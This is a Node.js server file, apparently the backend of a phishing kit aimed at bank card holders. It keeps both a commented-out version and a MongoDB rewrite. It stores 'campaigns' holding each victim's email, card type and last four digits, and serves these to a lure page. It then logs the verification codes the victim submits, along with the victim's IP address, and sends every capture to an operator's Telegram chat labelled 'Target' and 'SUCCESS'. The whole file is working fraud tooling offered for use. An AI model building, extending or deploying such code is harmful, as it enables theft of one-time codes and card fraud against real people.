// const express = require('express');
// const cors = require('cors');
// const bodyParser = require('body-parser');
// const fs = require('fs');
// const path = require('path');
// const { v4: uuidv4 } = require('uuid');

// const tgb = require('node-telegram-bot-api');
// const TelegramBot = tgb.default ? tgb.default : tgb; 

// const app = express();
// const PORT = 5000;

// app.use(cors());
// app.use(bodyParser.json());
// app.set('trust proxy', 1);

// // --- FILE PATHS ---
// const CONFIG_FILE = path.join(__dirname, 'config.json');
// const CAMPAIGNS_FILE = path.join(__dirname, 'campaigns.json');
// const LOGS_FILE = path.join(__dirname, 'logs.json');

// let config = { botToken: '', chatId: '' };
// let campaigns = []; 
// let logs = [];

// if (fs.existsSync(CAMPAIGNS_FILE)) campaigns = JSON.parse(fs.readFileSync(CAMPAIGNS_FILE));
// if (fs.existsSync(LOGS_FILE)) logs = JSON.parse(fs.readFileSync(LOGS_FILE));
// if (fs.existsSync(CONFIG_FILE)) config = JSON.parse(fs.readFileSync(CONFIG_FILE));

// let bot = null;

// // --- ROBUST ESCAPE FUNCTION ---
// const escapeMarkdown = (text) => {
//     if (!text) return '';
//     // Escape ALL Markdown special characters
//     return text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&');
// };

// // --- BOT INIT ---
// const initBot = () => {
//     if (config.botToken) {
//         try {
//             bot = new TelegramBot(config.botToken, { polling: false });
//             console.log("✅✅✅ Bot Instance Created Successfully");
            
//             if (config.chatId) {
//                 bot.sendMessage(config.chatId, `🔌 **Bot Restarted** - Ready!`)
//                     .then(() => console.log("✅ Test message sent"))
//                     .catch(err => console.log("❌ Failed to send test message:", err.message));
//             }
//         } catch (e) {
//             console.error("❌ Bot Init Exception:", e.message);
//             bot = null;
//         }
//     }
// };

// // --- ROUTES ---

// app.post('/api/admin/login', (req, res) => {
//     res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
// });

// app.post('/api/admin/config', (req, res) => {
//     config = { ...config, ...req.body };
//     fs.writeFileSync(CONFIG_FILE, JSON.stringify(config));
//     initBot();
//     res.json({ success: true });
// });

// app.get('/api/admin/campaigns', (req, res) => res.json(campaigns));
// app.get('/api/admin/logs', (req, res) => res.json(logs));

// app.delete('/api/admin/campaign/:id', (req, res) => {
//     const updatedCampaigns = campaigns.filter(c => c.id !== req.params.id);
//     campaigns = updatedCampaigns;
//     fs.writeFileSync(CAMPAIGNS_FILE, JSON.stringify(campaigns));
//     res.json({ success: true });
// });

// app.delete('/api/admin/logs/:id', (req, res) => {
//     try {
//         const idStr = String(req.params.id);
//         const index = logs.findIndex(log => String(log.id) === idStr);
        
//         if (index === -1) {
//             return res.status(404).json({ success: false, message: 'Log not found' });
//         }

//         logs.splice(index, 1);
//         fs.writeFileSync(LOGS_FILE, JSON.stringify(logs));
//         res.json({ success: true, message: 'Log deleted successfully' });
//     } catch (err) {
//         console.error("DELETE LOG ERROR:", err);
//         res.status(500).json({ success: false, error: err.message });
//     }
// });

// app.post('/api/admin/campaign', (req, res) => {
//     const newCam = {
//         id: uuidv4().substring(0, 8),
//         email: req.body.email,
//         cardType: req.body.cardType,
//         last4: req.body.last4
//     };
//     campaigns.push(newCam);
//     fs.writeFileSync(CAMPAIGNS_FILE, JSON.stringify(campaigns));
//     res.json({ success: true, id: newCam.id });
// });

// app.get('/api/target/:uid', (req, res) => {
//     const c = campaigns.find(x => x.id === req.params.uid);
//     res.json(c || { error: 'not found' });
// });

// // Inside /api/track/:uid endpoint, UPDATE this section:

// app.post('/api/track/:uid', (req, res) => {
//     try {
//         const { uid } = req.params;
//         const bodyData = req.body || {};
//         const type = bodyData.type || 'UNKNOWN';
//         const data = bodyData.data || {};
//         const c = campaigns.find(x => x.id === uid);
        
//         const newLog = {
//             id: Date.now(), 
//             uid, 
//             ip: req.ip || 'Unknown', 
//             type, 
//             data, 
//             targetName: c?.email || 'Unknown Target', 
//             timestamp: new Date().toISOString()
//         };

//         logs.unshift(newLog);
//         fs.writeFileSync(LOGS_FILE, JSON.stringify(logs));

//         // Escape ALL characters for Telegram Markdown
//         const safeEmail = escapeMarkdown(c?.email || uid);
//         const safeCode = escapeMarkdown(String(data.code || ""));
//         const safeType = escapeMarkdown(type);
//         const safeIp = escapeMarkdown(req.ip || 'Unknown');
//         const safeStatus = escapeMarkdown(data.status || '');

//         // --- BUILD MESSAGE WITH ATTEMPT LEVEL ---
//         let msg = `🔍 **${safeType}**
// 🎯 Target: *${safeEmail}*
// 💻 IP: ${safeIp}`;

//         if (data.code) {
//             // Show attempt number (1/3, 2/3, 3/3)
//             const attemptNum = data.attempt || 1;
//             const statusText = attemptNum === 3 ? '✅ SUCCESS' : '❌ FAILED';
            
//             msg += `\n\n💠 Code: *${safeCode}*`;
//             msg += `\n🔢 Attempt: ${attemptNum}/3 - ${statusText}`;
//         } else {
//             msg += `\n📝 Activity: ${escapeMarkdown(newLog.type)}`;
//         }

//         if (bot && config.chatId) {
//             bot.sendMessage(config.chatId, msg, { parse_mode: 'Markdown' })
//                 .catch(err => console.error("Telegram Error:", err.message));
//         }
        
//         res.json({ success: true, log: newLog });
//     } catch (err) {
//         console.error("TRACK ERROR:", err);
//         res.status(500).json({ success: false, error: err.message });
//     }
// });


// app.listen(PORT, () => {
//     console.log(`✅ Server running on http://localhost:${PORT}`);
//     console.log("--- Starting Bot Init ---");
//     initBot(); 
// });


const express = require('express');
const cors = require('cors');
const bodyParser = require('body-parser');
const path = require('path');
const { v4: uuidv4 } = require('uuid');
require('dotenv').config();

const tgb = require('node-telegram-bot-api');
const TelegramBot = tgb.default ? tgb.default : tgb; 
const mongoose = require('mongoose');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(bodyParser.json());
app.set('trust proxy', 1);

// --- MONGODB CONNECTION ---
const connectDB = async () => {
    try {
        await mongoose.connect(process.env.DATABASE_URL);
        console.log('✅ MongoDB Connected');
    } catch (err) {
        console.error('❌ MongoDB Connection Error:', err.message);
    }
};

// --- DATABASE MODELS ---
const CampaignSchema = new mongoose.Schema({
    id: String,
    email: String,
    cardType: String,
    last4: String,
    createdAt: { type: Date, default: Date.now }
});

const LogSchema = new mongoose.Schema({
    id: String,
    uid: String,
    ip: String,
    type: String,
    data: Object,
    targetName: String,
    timestamp: Date
});

const campaignsModel = mongoose.model('Campaign', CampaignSchema);
const logsModel = mongoose.model('Log', LogSchema);

const configSchema = new mongoose.Schema({
    botToken: String,
    chatId: String
});
const configModel = mongoose.model('Config', configSchema);

let bot = null;

const escapeMarkdown = (text) => {
    if (!text) return '';
    return text.replace(/[*&._()~`#+\-={}/[\]^]/g, '\\$&');
};

const initBot = async () => {
    try {
        const config = await configModel.findOne();
        if (config && config.botToken) {
            bot = new TelegramBot(config.botToken, { polling: false });
            console.log('✅ Bot Initialized');
            
            if (config.chatId) {
                try {
                    await bot.sendMessage(config.chatId, `🔌 **Bot Restarted** - Ready!`);
                } catch (err) {
                    console.log('⚠️ Bot message failed:', err.message);
                }
            }
        }
    } catch (e) {
        console.error('Bot Init Exception:', e.message);
    }
};

// --- ROUTES ---

app.post('/api/admin/login', (req, res) => {
    res.json({ success: req.body.user === 'admin' && req.body.pass === 'admin123' });
});

app.post('/api/admin/config', async (req, res) => {
    try {
        const { botToken, chatId } = req.body;
        await configModel.findOneAndUpdate({}, { botToken, chatId }, { upsert: true, new: true });
        await initBot();
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/admin/campaigns', async (req, res) => {
    try {
        const campaigns = await campaignsModel.find().sort({ createdAt: -1 });
        res.json(campaigns);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/admin/logs', async (req, res) => {
    try {
        const logs = await logsModel.find().sort({ timestamp: -1 });
        res.json(logs);
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/campaign/:id', async (req, res) => {
    try {
        await campaignsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.delete('/api/admin/logs/:id', async (req, res) => {
    try {
        await logsModel.deleteOne({ id: req.params.id });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/admin/campaign', async (req, res) => {
    try {
        const { email, cardType, last4 } = req.body;
        const newCampaign = new campaignsModel({
            id: uuidv4().substring(0, 8),
            email,
            cardType,
            last4
        });
        await newCampaign.save();
        res.json({ success: true, id: newCampaign.id });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.get('/api/target/:uid', async (req, res) => {
    try {
        const campaign = await campaignsModel.findOne({ id: req.params.uid });
        res.json(campaign || { error: 'not found' });
    } catch (err) {
        res.status(500).json({ error: err.message });
    }
});

app.post('/api/track/:uid', async (req, res) => {
    try {
        const { uid } = req.params;
        const { type, data } = req.body || {};
        
        const campaign = await campaignsModel.findOne({ id: uid });
        const newLog = new logsModel({
            id: Date.now().toString(),
            uid,
            ip: req.ip || 'Unknown',
            type: type || 'UNKNOWN',
            data: data || {},
            targetName: campaign?.email || 'Unknown',
            timestamp: new Date()
        });
        await newLog.save();

        // Telegram Alert
        const config = await configModel.findOne();
        if (bot && config?.chatId) {
            const safeEmail = escapeMarkdown(campaign?.email || uid);
            const safeCode = escapeMarkdown(String(data.code || ""));
            const safeType = escapeMarkdown(type);
            const safeIp = escapeMarkdown(req.ip || 'Unknown');

            let msg = `🔍 **${safeType}**
🎯 Target: *${safeEmail}*
💻 IP: ${safeIp}`;

            if (data.code) {
                const attemptNum = data.attempt || 1;
                const statusText = attemptNum === 3 ? '✅ SUCCESS' : '❌ FAILED';
                msg += `\n\n💠 Code: *${safeCode}*\n🔢 Attempt: ${attemptNum}/3 - ${statusText}`;
            }

            bot.sendMessage(config.chatId, msg, { parse_mode: 'Markdown' }).catch(console.error);
        }

        res.json({ success: true });
    } catch (err) {
        console.error('Track Error:', err);
        res.status(500).json({ error: err.message });
    }
});

// Initialize MongoDB and Bot
mongoose.connect(process.env.DATABASE_URL)
    .then(() => {
        console.log('✅ Connected to MongoDB');
        initBot();
    })
    .catch(err => console.error('❌ MongoDB Error:', err));

app.listen(PORT, () => {
    console.log(`✅ Server running on PORT ${PORT}`);
});
